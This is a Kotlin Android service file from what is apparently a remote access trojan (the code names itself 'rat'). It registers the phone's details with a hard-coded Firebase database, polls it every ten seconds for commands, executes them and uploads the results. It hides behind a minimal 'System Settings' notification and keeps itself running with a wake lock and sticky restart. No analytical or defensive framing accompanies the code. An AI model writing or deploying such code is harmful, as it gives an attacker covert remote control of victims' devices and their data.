package com.sohan.systemtools

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.net.ConnectivityManager
import android.net.Network
import android.net.NetworkCapabilities
import android.net.NetworkRequest
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import org.json.JSONObject
import java.util.UUID

class AgentService : Service() {
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private lateinit var client: NetClient
    private var wakeLock: PowerManager.WakeLock? = null
    private var netCallback: ConnectivityManager.NetworkCallback? = null

    private val deviceId by lazy {
        val prefs = getSharedPreferences("rat", MODE_PRIVATE)
        prefs.getString("id", null) ?: UUID.randomUUID().toString().replace("-", "").substring(0, 12).also {
            prefs.edit().putString("id", it).apply()
        }
    }

    override fun onCreate() {
        super.onCreate()
        try {
            val notif = buildNotification()
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    startForeground(1, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
                } else {
                    startForeground(1, notif)
                }
            } catch (e: Exception) {
                e.printStackTrace()
                try { startForeground(1, notif) } catch (_: Exception) {}
            }
        } catch (e: Exception) { e.printStackTrace() }

        try { acquireWakeLock() } catch (e: Exception) { e.printStackTrace() }
        try { client = NetClient() } catch (e: Exception) { e.printStackTrace() }

        try {
            val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
            val req = NetworkRequest.Builder()
                .addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET).build()
            netCallback = object : ConnectivityManager.NetworkCallback() {
                override fun onAvailable(network: Network) {
                    scope.launch { try { register(); poll() } catch (e: Exception) { e.printStackTrace() } }
                }
            }
            cm.registerNetworkCallback(req, netCallback!!)
        } catch (e: Exception) { e.printStackTrace() }

        scope.launch {
            try { register(); poll() } catch (_: Exception) {}
            while (true) {
                try { register(); poll() } catch (e: Exception) { e.printStackTrace() }
                delay(10_000)
            }
        }
    }

    override fun onTimeout(startId: Int) { super.onTimeout(startId); stopSelf() }
    override fun onTimeout(startId: Int, fgsType: Int) { super.onTimeout(startId, fgsType); stopSelf() }

    private fun acquireWakeLock() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "SystemTools::Agent")
        wakeLock?.acquire()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int) = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        try {
            netCallback?.let {
                val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
                cm.unregisterNetworkCallback(it)
            }
        } catch (_: Exception) {}
        try { wakeLock?.let { if (it.isHeld) it.release() } } catch (_: Exception) {}
        super.onDestroy()
    }

    private suspend fun register() {
        try {
            val payload = JSONObject().apply {
                put("name", "${Build.MANUFACTURER} ${Build.MODEL}")
                put("model", Build.MODEL)
                put("android", Build.VERSION.RELEASE)
                put("last_seen", System.currentTimeMillis())
            }
            client.put("/devices/$deviceId.json", payload.toString())
        } catch (e: Exception) { e.printStackTrace() }
    }

    private suspend fun poll() {
        val resp = client.get("/commands/$deviceId.json")
        if (resp.isNullOrEmpty() || resp == "null") return

        val json = JSONObject(resp)
        val keys = json.keys()
        while (keys.hasNext()) {
            val cmdKey = keys.next()
            val cmd = json.optJSONObject(cmdKey) ?: continue
            val cmdName = cmd.optString("cmd")
            val args = cmd.optJSONObject("args") ?: JSONObject()
            val result = try {
                Commands.execute(this, cmdName, args)
            } catch (e: Exception) {
                JSONObject().put("error", e.message ?: "error")
            }
            val resultPayload = JSONObject().apply {
                put("cmd", cmdName)
                put("data", result)
                put("created", System.currentTimeMillis())
            }
            client.post("/results/$deviceId.json", resultPayload.toString())
            client.delete("/commands/$deviceId/$cmdKey.json")
        }
    }

    private fun buildNotification(): Notification {
        val chId = "agent"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(chId, "System Service", NotificationManager.IMPORTANCE_MIN))
        }
        return NotificationCompat.Builder(this, chId)
            .setContentTitle("System Settings").setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_manage)
            .setOngoing(true).setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }

    companion object {
        const val FIREBASE_URL = "https://sohan-rat-default-rtdb.asia-southeast1.firebasedatabase.app"
    }
}
